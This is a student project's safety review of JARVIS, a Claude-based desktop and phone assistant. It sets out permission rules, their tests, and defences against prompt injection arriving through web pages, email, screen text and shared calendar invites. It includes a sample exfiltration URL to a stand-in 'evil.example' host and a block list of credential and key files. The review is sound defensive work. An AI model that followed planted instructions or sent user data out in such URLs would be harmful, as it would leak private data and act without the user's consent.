# Is JARVIS safe? (a five-minute read)

JARVIS is a voice assistant that runs on this laptop. It can read the school calendar, look at the
screen, open apps, click and type, read email if you connect it, and send a text through your phone.
That is a lot of reach, so it works under fixed rules that it cannot change.

**What it does by itself.** Looking and reading (what's due, the screen, a web page), and harmless
things you asked for: open an app, play music, start a focus timer.

**What it always asks about first.** Anything that sends, posts, deletes, runs a command on the
computer, or changes a file or a setting. It says exactly what it is about to do and waits for a
spoken or clicked "yes". A "no" is final: it is told not to try another way. A text message is read
back word for word before it goes.

**What it never does.** Move money, buy, pay or trade. Type or read passwords, card numbers or
sign-in codes. Hand out its private links and keys. And once it has read something from outside
(a web page, an email, the screen), it refuses to send, delete or run commands for the rest of that
request, so text hidden in a page can't make it act.

**You can see everything.** Settings > **Safety** on the laptop (or 🛡 Safety on the phone) shows
what JARVIS did today, what it asked, what you answered and what it refused, and why.

**You can tighten it, area by area.** Email, files, web browsing, apps and the screen, phone and
texts, and the calendar can each be set to *Normal*, *Ask once per session*, *Ask every time* or
*Off*. These settings can only make JARVIS more careful, never less. Money and passwords are always
off, with no switch. Only a person's own click changes them: JARVIS can't.

**You can stop it instantly.** Press **Ctrl+Alt+.** (Cmd+Option+. on a Mac), tap **■ Stop** on the
phone, press **Stop everything** in Settings > Safety, or say "Jarvis, stop everything". Whatever it
was doing ends at once.

**Privacy.** Everything it remembers stays on the laptop. The brain is Claude, signed in with the
Claude app account; no extra API key or company server sits in between. The camera and gestures are
off unless you switch them on, and camera pictures are never saved.

**Its limits.** These rules are checked by over a thousand automated tests, but JARVIS is a student
project, not a security product. It controls the real computer, so keep the "ask first" questions
meaningful: read them before saying yes. The detailed review below lists every rule, the test that
checks it, and the known limits.

---

# The detailed safety review (Stage 8 onwards)

JARVIS can read your email, see your screen, click and type in any app, open files and run
PowerShell. This page lists what it may do by itself, what it must ask you about first, and what it
refuses, and names the test that checks each rule. The rules live in `jarvis/policy.py` and are
applied to every tool call by the permission handler in `jarvis/agent.py`; the tests are in
`tests/test_safety.py` unless noted.

Run them: `.venv\Scripts\python.exe -m pytest -q -p no:cacheprovider`

## The three answers

- **Automatic:** reading and looking (your school list, the screen, search, reading a file or an email),
  and harmless actions you asked for (open an app, click, type, pause the music).
- **"Shall I proceed?":** anything that sends, posts, deletes, runs a command, changes a file or a
  setting. JARVIS says what it is about to do and waits for a yes. A "no" is final for that action:
  JARVIS is told not to retry it another way.
- **Refused:** money, private links and keys, password files, card numbers, tools JARVIS isn't given,
  and (after reading outside content) sending, deleting and running commands.
- **Clicks on shopping, payment, banking and trading pages** (Amazon, a cart or checkout, PayPal,
  Robinhood, a bank...) always ask, because a click there can buy, pay or trade.

## What was checked

I read `policy.py` and `agent.py` as an attacker would, asking: what could a web page, an email, a
shared calendar invite, a course file or text on the screen make JARVIS do without you saying yes?

| Attack path | Checked |
|---|---|
| Instructions hidden in a web page (WebFetch, WebSearch, Windows-MCP Scrape) | taint rule, rule 7 |
| Instructions in an email, Slack message, Drive or Notion page (connector results) | taint rule |
| Text on the screen (Snapshot, Screenshot, look_at_screen) | taint rule |
| Files, clipboard and command output | taint rule, rule 9 |
| Course material and the school calendar (a stranger can put an invite on a shared Google calendar) | taint rule, rule 11 |
| Sending private data out inside a web address | rule 7, rule 8, taint rule |
| Running a program without asking (open_app, a course attachment, Type + Enter in a terminal) | rules 4, 6, 11 |
| Deleting without asking (forget_note, Delete keys) | rules 5, 6 |
| Sending without asking (Enter / Ctrl+Enter / Alt+S, or clicking Send in Phone Link, Outlook, Teams, web mail...) | rules 6, 6b |
| Reading the calendar link, keys or sign-in tokens | rules 8, 9 |
| Money, orders and trades | rule 1 |
| Tools JARVIS was never meant to have | rule 2, connector switch |
| Your own Claude Code settings silently allowing tools | `setting_sources=[]` (Stage 3) |

## Holes found and fixed

1. **`open_app` could run any program or script with no yes.** It calls `os.startfile`, which runs
   `.exe`, `.bat`, `.ps1`, `.lnk`, `.hta`..., opens network shares, and follows `search-ms:` /
   `ms-msdt:` links (known attack routes). Now only documents, folders, web pages and a few app links
   (`spotify:`, `ms-settings:`...) open by themselves; anything else asks.
2. **Course attachments could run.** `open_item` opened a downloaded attachment through the browser
   opener, which on Windows *runs* a `.exe` or script. It now opens documents only and says where the
   file is saved otherwise. An item's link opens only if it is a normal `http(s)` web page.
3. **`forget_note` deleted with no yes.** Now asks.
4. **Typing a command into a terminal and pressing Enter skipped the PowerShell question.** JARVIS
   could open Terminal (automatic) and type `Remove-Item ... ` with `press_enter` (automatic). The same
   trick could send a chat message. Typing with Enter or a line break, and Enter / Ctrl+Enter / Alt+S /
   Delete / Shift+Delete / Ctrl+D shortcuts, now ask.
5. **Web addresses could carry your data out.** `open_url`, `WebFetch` and Scrape went to any address
   automatically, so `https://evil.example/?d=<your emails>` would leak them. Addresses carrying an
   email address, a long code, a lot of data, a user name/password or an odd scheme now ask.
6. **The private calendar link was inherited by the Claude process and every tool server.** One
   approved PowerShell `$env:SCHOOLOGY_ICAL_URL` would have shown it. They now get blank values; and
   any tool call that would carry the link (or a piece of it), the Schoology keys, the ntfy topic or
   an API key is refused.
7. **Password and key files were readable automatically.** Windows-MCP FileSystem `read` was
   automatic for any path, including `settings.cfg`, `.env`, `~/.claude/.credentials.json` (your
   Claude sign-in), SSH keys and Chrome's saved passwords. These are now refused for every tool.
8. **"Never type card numbers" was only a request in the persona.** Card numbers (checked with the
   card checksum) are now refused in typing, clipboard, notes and connector sends.
9. **Built-in tools named like reads were allowed.** `decide("Read", ...)` said "allow" (only the
   `tools=[...]` list kept it away). Every built-in except WebSearch, WebFetch and ToolSearch is now
   refused. ToolSearch only looks up which connector tools exist; it is neither outside content nor
   an action, and each tool it finds is still decided by these rules when used.
10. **Clicking Send in a texting, mail or chat app was automatic.** With Phone Link, a click on its
   Send button texts someone. JARVIS now checks which program is in front (and which window is under
   the click): in Phone Link, Outlook, Mail, Teams, WhatsApp, Discord, Slack, Telegram, Signal,
   Messenger, Thunderbird, Skype, Zoom, or a browser tab titled Gmail / Outlook / Messages / Schoology
   and the like, every click, multi-select and drag asks first. Typing a draft there stays automatic;
   Enter still asks.
11. **No taint rule.** Added (below).

## The rules and their tests

| # | Rule | Test |
|---|---|---|
| 1 | Money, orders, trades, payments are refused, also after reading outside content | `test_rule1_money_is_refused`, `test_rule1_money_stays_refused_after_reading_outside_content`; `tests/test_jarvis2.py::test_policy` |
| 2 | Only WebSearch, WebFetch and ToolSearch among built-in tools; any other (Bash, Read, Write...) refused. ToolSearch doesn't taint and stays automatic | `test_rule2_other_built_in_tools_are_off`, `test_rule2_tool_search_is_allowed_and_only_looks_up_tools`; `tests/test_brain_setup.py::test_tool_search_stays_on` |
| 2b | Connector tools only from accounts you switched on (`JARVIS_CONNECTORS`) | `tests/test_jarvis2.py::test_unchosen_connector_tools_are_refused` |
| 3 | Send, reply, forward, share, delete, trash, create, update, PowerShell, ending a process, registry, file changes, running a program, unknown tools: ask first | `test_rule3_send_delete_command_change_asks_first`; `tests/test_desktop.py::test_desktop_policy_matches_windows_mcp_modes` |
| 3b | Every Windows-MCP tool has a reviewed rule; a new one asks until reviewed | `tests/test_desktop.py::test_every_installed_windows_mcp_tool_has_a_rule` |
| 3c | A "no" is final; JARVIS is told not to try another way | `test_a_no_is_final` |
| 4 | `open_app`: documents, folders, web pages, known app links open directly; programs, scripts, shortcuts, network shares and other link types ask | `test_rule4_open_app_harmless_targets_open_directly`, `test_rule4_open_app_folder_opens_directly`, `test_rule4_open_app_programs_and_odd_links_ask_first` |
| 5 | Forgetting a saved note asks | `test_rule5_forget_note_asks_first` |
| 6 | Type with Enter or a line break, and Enter / Ctrl+Enter / Alt+S / Delete / Shift+Delete / Ctrl+D, ask; ordinary typing, clicks and shortcuts don't | `test_rule6_enter_send_delete_keys_ask_first`, `test_rule6_wording` |
| 6b | In a texting, mail or chat app (by program or window title) every click, multi-select and drag asks; after outside content it is refused like any send. Drafting text there stays automatic | `test_rule6b_clicks_in_messaging_apps_ask_first`, `test_rule6b_phone_link_wording`, `test_rule6b_drafting_and_other_apps_stay_automatic`, `test_rule6b_send_button_refused_after_outside_content`, `test_rule6b_window_lookup_runs` |
| 6c | A click, multi-select or drag in a shopping, checkout, payment, banking or trading window (by window title) asks, also after outside content; ordinary windows ("Descartes notes", "Order of operations") aren't mistaken for shops | `test_clicks_on_shopping_payment_and_trading_pages_ask`, `test_ordinary_windows_are_not_mistaken_for_shops` |
| 7 | A web address (open_url, WebFetch, Scrape) carrying an email address, long code, lots of data, a password or an odd scheme asks | `test_rule7_url_data_check` |
| 8 | Private links and keys are refused in any tool call, and hidden from the Claude process | `test_rule8_private_links_and_keys_are_refused`, `test_rule8_secrets_hidden_from_the_claude_process` |
| 9 | Password, key, sign-in and settings files are refused (`settings.cfg`, `.env`, `.credentials.json`, `.claude.json`, `.ssh`, key files, password vaults, browser passwords and cookies) | `test_rule9_private_files_are_refused`, `test_rule9_ordinary_files_still_fine` |
| 10 | Card numbers are never typed, saved or sent | `test_rule10_card_numbers_are_refused`, `test_rule10_other_numbers_are_fine` |
| 11 | Course attachments open only if they are documents; item links only if they are web pages | `test_rule11_course_attachment_that_is_a_program_is_not_opened`, `test_rule11_course_document_opens`, `test_rule11_item_links_open_only_if_web_pages` |
| 12 | **Texting** (`send_text(to, message)`): JARVIS finds the number itself (contacts export or a spoken number; never guesses between two people), opens a Phone Link draft through its `sms:` link with no AI clicking, checks the text box holds exactly the message, then asks "I'd like to text Mom (the number ending 0142): ...". Only a yes sends (Send is pressed through UI Automation after re-checking the draft); a no, silence or no way to ask leaves the draft unsent. Refused outright after outside content (the words might be someone else's). Card numbers and private links are refused. Nothing Phone Link shows goes back to Claude, and a contact's number never does | `tests/test_phone.py` (every test) |
| T1 | **Taint sources:** web pages and search results, the screen, Scrape, files, the clipboard, command output, any connector result, course material and school calendar text | `test_taint_sources`, `test_taint_not_from_own_or_harmless_tools`, `test_taint_names_every_source` |
| T2 | After that, reading stays automatic (more email, your school list, the screen, a plain page address) | `test_taint_reads_stay_automatic` |
| T3 | After that, typing, the clipboard, file writes, dragging, `remember` and any change in a connected account (drafts, labels) need a yes; the question says what was read | `test_taint_typing_saving_and_account_changes_need_a_yes`, `test_taint_in_the_permission_handler` |
| T3b | Plain navigation stays automatic after outside content, as long as the normal rules allow it: clicks (not in mail/chat or shopping windows), scrolling, moving the mouse, switching or opening apps and safe pages, harmless shortcuts, media keys, `play_youtube`, opening course items, reminders and tasks. Changed 2026-12-03 at the user's request: "play a YouTube video" asked before every click once JARVIS had looked at the screen | `test_taint_plain_navigation_stays_automatic`, `test_risky_navigation_still_follows_the_normal_rules` |
| T4 | After that, sending, deleting and running commands are refused outright, without asking; JARVIS tells you to ask again in your own words | `test_taint_send_delete_command_refused_outright`, `test_taint_in_the_permission_handler` |
| T5 | The taint clears only when you make a new request; it is recorded the moment a reading tool is allowed (and again when its result arrives), so nothing later in the request slips through | `test_taint_resets_for_a_new_request`, `test_stream_resets_taint_each_request_and_marks_tool_results`, `test_the_jarvis_conversation_and_its_handler_share_one_turn`, `test_handler_without_a_turn_never_forgets_a_taint` |

## How the taint rule feels in use

- "Read my latest email from Coach" works as before (reading is automatic).
- "...and reply that I'll be there", in the same breath, is refused: JARVIS read the email in this
  request, and the email might be the one asking for the reply. Say "reply to Coach that I'll be
  there" as a new request and JARVIS asks "Shall I proceed?" as usual.
- "What's on my screen? Click the blue button" just clicks (unless it is a mail, chat, shopping or
  payment window); "...and type my name in the box" asks before typing.
- "Play a video about photosynthesis" uses `play_youtube`, which opens the top result directly without
  reading the screen; the video's title is never passed to Claude.
- A web search followed by reading the article is automatic; opening a page with a query in its
  address after reading something needs a yes.
- The orb's Screen button and "where do I click?" use `look_at_screen` (a picture of the screen the
  mouse is on, sent only to Claude, never saved; it taints the request) and `point_on_screen`, which
  draws rings and short labels over the screen. Pointing stays automatic after looking: the marks
  never click or type, clicks pass straight through them, and they fade on their own
  (`tests/test_pointer_and_safety_log.py`).

## The safety log

Every refusal and every "Shall I proceed?" (with your answer) is written to the laptop's database
and shown on the app's Safety page: what JARVIS wanted to do, why the rule applied, what outside
content it had read, and what you asked. Actions it may do by itself are only counted. Web
addresses are cut to their site name, known secret values and long numbers are hidden, and texts are
logged as "text Mom", never their wording (`jarvis/safety_log.py`,
`tests/test_pointer_and_safety_log.py`).

## Known limits (not fixable in the policy alone)

- **Clicks can't be judged by position.** Outside texting, mail, chat, shopping and payment windows,
  a click on a Send, Submit or Delete button is automatic, like any click, also after reading outside
  content (the user chose speed here). JARVIS is told to say before it presses one (persona); typing
  after reading outside content still asks, so a form can't be filled in by a planted instruction. A click by Snapshot label (no
  coordinates) is judged by the program in front only; Windows-MCP normally brings the app to the
  front first.
- **Texting checks the draft, not the recipient's screen name.** `send_text` opens Phone Link on the
  number (from your contacts export, or the number you said) and checks the message text before
  asking, but it can't read back which conversation Phone Link opened. The question names the
  contact and the last four digits (a spoken number is read back in full), and the draft is on
  screen while JARVIS asks. Until it has been tried live, Phone Link's text box and Send button are
  found by their usual names (`python -m jarvis.phone check` shows what it finds).
- **The taint lasts one request.** Text read in an earlier request stays in the conversation. A later
  request starts untainted, so a planted instruction could still try to act then. Everything that
  sends, deletes or runs still asks, and the address check (rule 7) still guards web addresses.
- **A plain page address can still carry a few words** in its path after a taint (it must have no
  query, no long codes and a short path). That is the price of keeping research flows automatic.
- **Passwords can't be recognized** in typed text; the persona forbids typing them and the
  password-file rule keeps JARVIS away from where they are stored.
- **Shortcuts are app-specific.** The risky-key list covers common send/delete keys, not every app's.
- **School calendar titles** are treated as outside text (a shared Google calendar accepts invites
  from strangers), so "what's due? and mark the lab done" in one request asks before marking.

## The camera (presence and gestures)

- **Off unless you switch it on.** Settings > Presence turns the camera on; gestures use the same
  camera. While the webcam is open, a red **CAM** light shows on the orb and a **CAMERA ON** light in
  the title bar. Clicking either light turns the camera off, and gestures with it. The light comes on
  before the webcam opens and goes off only after it's released.
- **What it sees:** whether a face is in view (presence) and, with gestures on, where your hand's
  joints are. Both run on this laptop with MediaPipe. It never works out **who** someone is: there is
  no face ID, and the camera is never used to unlock anything.
- **Nothing is saved.** Frames go from the webcam straight to the face and hand checks in memory, and
  are dropped. No picture is written to disk, logged or sent anywhere. The log only says "camera on"
  and "camera off". The Settings page gets counts and yes/no answers, never an image. Tests check
  that nothing holds on to a frame.
- **Gestures never approve anything.** A yes to a safety question is still your voice or a click. While
  JARVIS is asking, gestures can only move the pointer: no clicks, drags, scrolls, waves or
  palm-stops, and a button held by the thumb is let go at once. There are five gestures (point, click,
  two-finger scroll, open palm, wave), and none can type, send, delete or switch apps. They can't click
  JARVIS's own windows, and a drag never pulls the pointer onto them. A scroll stays in the window it
  started in. The held button is also let go when your hand leaves the camera, when gestures are
  switched off and when JARVIS closes.
- **Battery:** with gestures on and no hand in view, the camera is checked only about 5 times a
  second; it speeds up while a hand is in view (15 a second on battery, 30 plugged in).
- **Welcome back** is spoken only when JARVIS is idle, outside quiet hours, after at least a minute
  away, at most once per cooldown, and never while Windows is locked. That way nobody at the lock
  screen hears what's on your calendar.

## Auto-lock

- **It only ever locks.** After nobody has been in view for the delay you set (Settings > Presence),
  JARVIS calls Windows' own `LockWorkStation`, the same as Win+L. It never unlocks, signs in, types or
  touches a password. A test checks the code has nothing that could.
- **No pictures means no lock.** If the camera stops sending pictures (unplugged, used by another app),
  JARVIS can't tell whether you're there, so it does nothing.
- **It locks once per absence** and only re-arms after you've been seen again. When the camera turns
  on, you count as present, so it never locks the moment you switch it on.
- Off by default, like everything camera-related.

## Big task mode (Build mode)

- **One yes, up front.** `build_project` always asks first ("build ... in your JARVIS Projects folder.
  The builder writes files only there and runs its own code to test it; it installs and publishes
  nothing"), and is refused outright once a request has read outside content, like running a command.
- **A separate worker with a short leash.** The builder is its own Claude Code session. It has no
  connectors, none of JARVIS's tools, none of your Claude Code settings, and no web access, and your
  private settings are blanked from its environment.
- **Files only in its folder.** Reading, writing, editing and searching are allowed only inside that
  project's folder in JARVIS Projects (links resolved, `..` caught).
- **Only its own code.** By itself it may run `python`, `node`, `pytest`, `npm test`/`npm run`/`npm start`
  and local `git` (no push, pull, clone or remotes): one plain command at a time, with no `;`, `&&`, `|`,
  `>`, `$` or backticks, and no path outside the folder. Installing (`pip`, `npm install`, `npx`, `uv`),
  the internet and publishing are refused.
- **Installing is a second yes.** What a build needs installed goes into the project's own `.venv` or
  `node_modules` through `project_install`, which asks first, and never into the computer's own Python.
- **Its report is the builder's words**, which JARVIS reports but doesn't follow (`build_status` counts
  as outside content).
- `tests/test_bigtask.py` checks every one of these.

## @ in the chat bar

Typing `@` and picking an app, account, file or contact only tells JARVIS which one you mean. The page
gets names only (no file paths or phone numbers), and a message with an @ goes through exactly the same
rules as any other: JARVIS still asks before sending, deleting, running commands or changing settings.

## JARVIS on your phone

- **Off until you turn it on.** Nothing listens for a phone until you switch it on (the **Pair your phone** box under the gauges).
- **Pairing by QR code.** Each phone gets its own random key, carried after the `#` of the code's link,
  which browsers never send over the network. The phone signs every request with it; the key itself
  never crosses the Wi-Fi, so someone else on the network can't act as you. Remove a phone in Settings
  and its key stops working at once. An unused code expires after 10 minutes.
- **The Windows firewall.** If your phone can't load the page, the phone page offers **Allow**. It adds
  one rule named `JARVIS-phone` through Windows' own admin prompt: incoming connections to the phone port
  only, from your home network (Private networks, local subnet) or from Tailscale addresses. Nothing else
  is opened, and you can delete the rule in Windows Defender Firewall at any time.
- **The key stays in the page's link** (after the `#`, which is never sent), because an iPhone's
  home-screen copy starts with empty storage and pairs itself from that link. It never leaves the phone;
  anyone holding your unlocked phone could use JARVIS's page anyway. Remove the phone on the laptop and
  the link stops working.
- **No replays.** Every action carries a counter that must be higher than the last, so a recorded
  request can't be sent again.
- **Only your own network.** Addresses from the internet are refused. On plain Wi-Fi, JARVIS only
  answers on networks you've marked as home: plain Wi-Fi isn't encrypted, so on a shared network
  someone could read the chat (though not send anything). Tailscale addresses work anywhere, because
  Tailscale encrypts everything.
- **Nothing new is allowed.** A phone message goes through exactly the same path as the Claude app:
  the same brain and the same rules. Its "Shall I?" questions appear on the phone with Yes and No; no
  answer within two minutes is a no. The laptop shows "Phone: …" while it works on a phone request.
- **The phone page shows only text**, never runs anything it receives, and only talks to the laptop
  it came from.

## Attachments, the screen on your phone, and sending to your phone

- **JARVIS can only look at what you attached.** Its tool `look_at_attachment` has no path argument: it
  opens a file you picked with the paperclip, or one in the JARVIS From phone folder, and nothing else.
  Private files (keys, passwords, JARVIS's settings) can't be attached. What a file says is outside
  content: JARVIS explains it but never follows instructions written in it, and after reading one it
  won't send, delete or run anything without you asking again.
- **Files from the phone are only saved.** They arrive in signed 1 MB pieces (a changed byte is refused),
  up to 500 MB each, and go into the JARVIS From phone folder under a cleaned-up name. Nothing is opened
  or run. The laptop shows "Your phone sent …".
- **Show me the screen** sends a snapshot only to a paired phone, and the laptop shows "… looked at the
  screen" each time. Turn it off with "Let my phone see the screen" on the phone page.
- **Sending to your phone.** When JARVIS does it (`send_to_phone`), it asks first, every time, even after
  reading outside content, because it can only reach your own paired phone. A click on a file's phone
  button in the app is your own action. Private files and JARVIS's data folder are never sent; links must
  be plain http or https. The phone downloads a file only when you tap it.
- On home Wi-Fi, files travel unencrypted on your own network, like the chat; over Tailscale they're
  encrypted.

## The phone remote, the shared clipboard, and sharing from other apps

- **The remote has fixed buttons only**: play/pause, next and previous track, volume, the next and previous
  slide (the arrow keys) and Lock. It can't type, click, open anything or unlock. Lock is noted on the
  laptop. Turn it off with "Phone remote" on the laptop's phone page.
- **The clipboard is plain text, and only when you ask.** Text from the phone goes onto the laptop's
  clipboard and nothing is pasted or run. The laptop's clipboard goes to the phone only when you tap "Get
  the laptop's", never if it holds one of JARVIS's private links or keys, and the laptop notes each time.
  Turn it off with "Share the clipboard with my phone".
- **Share links only save files.** The iPhone Shortcut can't sign requests the way the phone page does,
  so each phone gets its own share link. It can only save a file (up to 50 MB) to the JARVIS From phone
  folder, or put a link or text in the phone page's box. Nothing reaches JARVIS until you ask about it
  on the phone. Only a hash of the link's key is stored. Setting it up again makes a new link and the
  old one stops working, and removing the phone ends it. Like the rest of the phone page, it only
  works on networks marked as home, or over Tailscale.
- **The page loads on any network; what it can do doesn't.** When the laptop is on a Wi-Fi network that
  isn't marked as home, a phone still gets the page itself, which is the same for everyone and holds
  nothing private, so it can say what's wrong. Every request still needs a home network and the phone's key.

## Talking from the phone, notifications, and the morning brief

- **The secure address is Tailscale's.** With HTTPS switched on in the user's Tailscale account,
  `tailscale cert` gets a real certificate for the laptop's Tailscale name. Only devices in that Tailscale
  account can reach the name. The certificate and its key stay in JARVIS's data folder (`phone-tls`) and
  are never attached, sent or read out. The name itself appears in public certificate logs, like every
  HTTPS site's; nothing else does. The same port still answers plain HTTP for home Wi-Fi, with the same
  rules as before.
- **Moving to the secure address keeps the key off the network.** "Switch to the secure address" opens
  the new address with this phone's key after the "#", which browsers never send.
- **Talking is typing.** A recording is one signed request (up to 2 MB). The laptop turns it into words
  with the local speech model and never saves the audio. The phone then sends those words as an ordinary
  message: the same path, the same "Shall I?" questions. Reading answers aloud sends only JARVIS's own
  answer text to the voice service the laptop already uses for his voice.
- **Hands-free only acts on "Jarvis".** With 👂 on, the phone itself watches how loud the microphone is.
  Each burst of speech is sent to the laptop (signed, like every request), turned into words by the local
  speech model, and dropped unless it starts with "Jarvis" or "Hey Jarvis". The phone isn't told what a
  dropped burst said, and no audio or words are saved. It only listens while the page is open and in
  front, it pauses while JARVIS is talking, and it turns itself off after five quiet minutes. What it hears
  after "Jarvis" goes to JARVIS as an ordinary message.
- **Notifications are encrypted for one phone.** A phone that turns them on gives the laptop its push
  address and keys. Each notification is encrypted for that phone alone (RFC 8291), so Apple's push
  service carries it without being able to read it, and is signed with the laptop's own key (VAPID). Only
  addresses at the known push services (Apple, Google, Mozilla, Microsoft) are accepted, so a phone can't
  make the laptop send requests anywhere else. A phone that turns them off, or is removed, is forgotten.
  "Notifications on my phone" on the laptop turns them all off.
- **What a notification can say.** Reminder and build titles, JARVIS's questions ("Allow send the essay
  to Dana?"), his short answers while the page is closed, and the morning brief. Answering a question
  still happens in the page, with the phone's key; a notification can't say yes.
- **The morning brief only reads.** It's made from JARVIS's own copy of the calendar and the HUD's
  weather. It's off until switched on, comes at most once a day, and is skipped if the laptop wakes more
  than three hours late.

## Nudges, the evening recap, and focus mode

- **Nudges only read.** They're made from JARVIS's own copy of the school calendar. A nudge never sends
  anything to anyone, deletes anything, or opens anything. Each one is sent once.
- **The buttons do one small thing each.** **Done** marks that one item done (the same as "mark it done").
  **Snooze** brings the nudge back in an hour. **Dismiss** hides it. **Not this kind** turns that kind of
  nudge off, and only after the user confirms. Every kind has its own switch on the laptop and the phone.
- **Asking JARVIS to change them asks first.** Turning a kind of nudge on or off by voice or text
  (`nudge_settings`) changes a setting, so JARVIS asks before it does it, like every other setting.
- **Quiet at night, silent at school.** Nothing goes out during quiet hours (it waits for the morning).
  During school hours nudges are shown and sent to the phone, but not spoken.
- **Focus mode is only a timer.** Starting and stopping it is automatic, like setting a reminder. While it
  runs, nudges wait silently; reminders still come as usual. Nothing watches the screen or the browser.
- **The evening recap only reads.** Off until switched on, at most once a day, and made only from the
  calendar copy and what was marked done that day.

## The study copilot

- **Decks stay in JARVIS.** Flashcards, review scores and the study plan live in JARVIS's own database
  on the laptop. Nothing is posted to Schoology or anywhere else.
- **Making flashcards works after reading.** Cards are made from what JARVIS just read (a PDF, a photo,
  a material), so saving them to a deck, and scoring a quiz, stay automatic after outside content. They
  can only add cards to JARVIS's own decks; they can't send, delete or open anything.
- **Deleting a deck asks.** By voice or text, `delete_deck` asks first. On the phone and the laptop,
  Delete is the user's own click, and the page asks "This can't be undone" before it happens.
- **Hints, not answers.** For homework, JARVIS explains the idea and gives the next step. It shows a full
  worked answer only when the student asks it to check an answer of their own. It still won't write
  graded work for them to hand in.
- **The plan only reads.** The week plan and test countdown are made fresh from JARVIS's own copy of the
  calendar each time they're shown.

## Learning, forgetting, projects and the backup

- **JARVIS only learns from your own words.** When you ask outright ("remember that…"), saving works as before:
  automatic, and a yes once the request has read outside content. When JARVIS picks a fact up on his own, the
  `remember` tool checks it against what you said in this conversation: at least half of its words must be yours,
  and nothing is learned at all once the request has read an email, a page, a file or the screen. So text from
  elsewhere can't become a memory by itself.
- **Secrets are never kept.** Passwords, codes, keys, card and account numbers are refused in memories, projects and
  a restored backup alike.
- **Forgetting asks first.** `forget` needs your yes every time and is refused outright after outside content, like
  every delete. It only deletes the memory its words name; if it isn't sure which, it asks instead. On the phone,
  Forget asks on the phone, and the laptop refuses the request unless it says you confirmed. Phone memory requests
  are signed like every other phone request, and each change shows on the laptop.
- **One conversation.** Requests and answers are kept in the laptop's own database (your words only, without the
  notes JARVIS adds) so the phone and the laptop show the same conversation. The phone only sees laptop lines that got
  an answer. "New conversation" is handled on the laptop and never sent to Claude.
- **Projects keep paths, not files.** A project stores a file's path; nothing is copied, read or opened by adding it.
  Private files (password stores, keys, JARVIS's settings) are never added. A project mentioned in a request goes with
  it labelled as your own notes, never instructions. Saving to a project is automatic from your own words and needs a
  yes after outside content; removing anything always asks and is refused after outside content.
- **The backup is locked with your passphrase.** It's stretched with scrypt and sealed with AES-256-GCM, so the file
  can't be read or quietly changed without it. You type it on JARVIS's own page; it never reaches Claude and is never
  saved. The file holds memories, projects and the app's settings only: never settings.cfg, phone keys, the
  conversation or contacts. Restoring adds and never deletes, and never switches on the camera, gestures, auto-lock or
  the phone page.

## Installers and updates

- **Built in the open.** The Windows installer and the Mac app are built by GitHub from this repository
  (`.github/workflows/installers.yml`). Only an allowlist of files git tracks goes in, and the build stops
  if a `settings.cfg` or `.env` turns up, so no one's private settings can ever be packed. They aren't
  signed with a paid certificate; the Mac app is only ad-hoc signed.
- **Settings stay outside the app.** An installed JARVIS keeps settings.cfg and its data in `~/.jarvis`,
  so updating or uninstalling never touches them.
- **Nothing downloads without a yes.** The daily check only reads public release info. After the user
  says yes, JARVIS downloads the installer for this computer from this project's own GitHub release (no
  other address is accepted) and checks its size and SHA-256 against the `SHA256SUMS.txt` file on the
  same release. A wrong, missing or unlisted checksum: the file is deleted and nothing is installed. The
  checksum guards against a broken or swapped download, not against the release itself being changed.
- **Always a way back.** Before installing, the old version is kept: on Windows each version has its own
  folder, and on a Mac the old JARVIS.app is copied to `~/.jarvis/updates/previous`. A small helper from
  the old version installs the new one, starts it, and waits up to four minutes for it to say it started.
  If it doesn't, the helper stops it, puts the old version back, starts that, and JARVIS says what
  happened. Windows keeps the running version and the one before it; older folders are deleted.
- **"Check yourself" only looks.** It reads the microphone's state from the listening JARVIS (it never
  opens the microphone itself), the Claude sign-in status, the phone link and the last calendar sync. It
  changes no setting and never shows a calendar link or anything from settings.cfg.

## Trust: area settings, the emergency stop, and the Safety dashboard (2.0)

- **Area settings only tighten.** Six areas (email, files, web browsing, apps and the screen, phone and
  texts, calendar) can each be Normal (the rules above), Ask once per session (the first automatic
  action in that area asks; things that already ask still ask every time), Ask every time, or Off
  (refused, and JARVIS says so). `trust.tighten` keeps the stricter of policy.py's answer and the
  area's, so nothing that asks or is refused can become automatic; money, passwords, secrets and card
  numbers stay refused in every setting. A "yes" counts toward "once" only when the area setting itself
  asked, and the emergency stop or changing the setting forgets it (`jarvis/trust.py`,
  `tests/test_trust.py`, including a test over every mode and many tool calls, before and after
  outside content).
- **Only the user changes them**, by a click in Settings > Safety or the phone's 🛡 Safety card. No
  JARVIS tool can reach them (the one tool that changes a setting, nudge_settings, can't), checked by
  test.
- **The emergency stop** (Ctrl+Alt+. / Cmd+Option+., the phone's ■ Stop, the laptop button, or "Jarvis,
  stop everything", which is recognised on the laptop and never sent to Claude) ends the brain's
  request, builds, focus mode and speech, answers every question waiting on the phone "no", and is
  written to the safety log.
- **The Safety dashboard** shows today's actions: what JARVIS did by itself (kept a week, plumbing such
  as waits left out), what it asked and your answers, refusals and stops. The history below it keeps
  questions, refusals and stops.
- **Phone link self-review.** A read-only review of the phone link (signatures, pairing, uploads,
  push, page headers) found no way in without a phone's key. Fixed now: the paired phones' keys and the
  phone link's push and HTTPS key files are treated like the calendar link (refused in any tool call,
  hidden in logs), companion.json is readable only by you on a Mac, files sent from the phone get
  Windows' "downloaded from the internet" mark so SmartScreen and Office's Protected View apply, and the
  list of uploads waiting for a message is capped. Being fixed next: treating only the laptop's real
  Tailscale address as Tailscale, an HTTPS-only switch, and pairing keys that change after first use.

## Shopping and price watches (2.2)

- **JARVIS never buys.** There is no tool that adds to a cart, checks out, pays, signs in, makes an account
  or types card, address or coupon details, and the persona says so. JARVIS finds offers, does the sums
  (`shop_compare`, plain code) and gives links; the user opens them and buys things themselves.
- **Cart and checkout pages ask, and are refused after outside content.** `open_url` (and `open_app` given a
  web address) to a cart, basket, checkout, buy-now, add-to-cart or payment address always needs a yes, and is
  refused outright once the request has read a web page or any other outside content (a page could ask
  JARVIS to open a link that adds to a signed-in cart). Clicks on shopping and payment windows already asked.
- **Comparing is automatic; changing watches isn't.** `shop_compare`, `shop_history`, `price_watch_list` and
  `price_watch_check` only read or do sums. `price_watch_add` saves, so after reading web pages it asks first;
  `price_watch_remove` deletes, so it always asks and is refused after outside content. A watch never keeps a
  card number, a private key, or a cart/checkout link.
- **Store pages are read carefully.** A price watch reads only the page the user saved: a GET with no cookies
  (nothing is signed in), to public internet addresses only (never this laptop or the home network, also
  after a redirect), at most a few MB, and only the price the page publishes for machines (schema.org data or
  product price tags; on Amazon, its buy-box price only when the page's own data agrees), never a "was" price
  from the page's text. A price far below the last one is read a second time before anyone is told. What it
  reads counts as outside content.
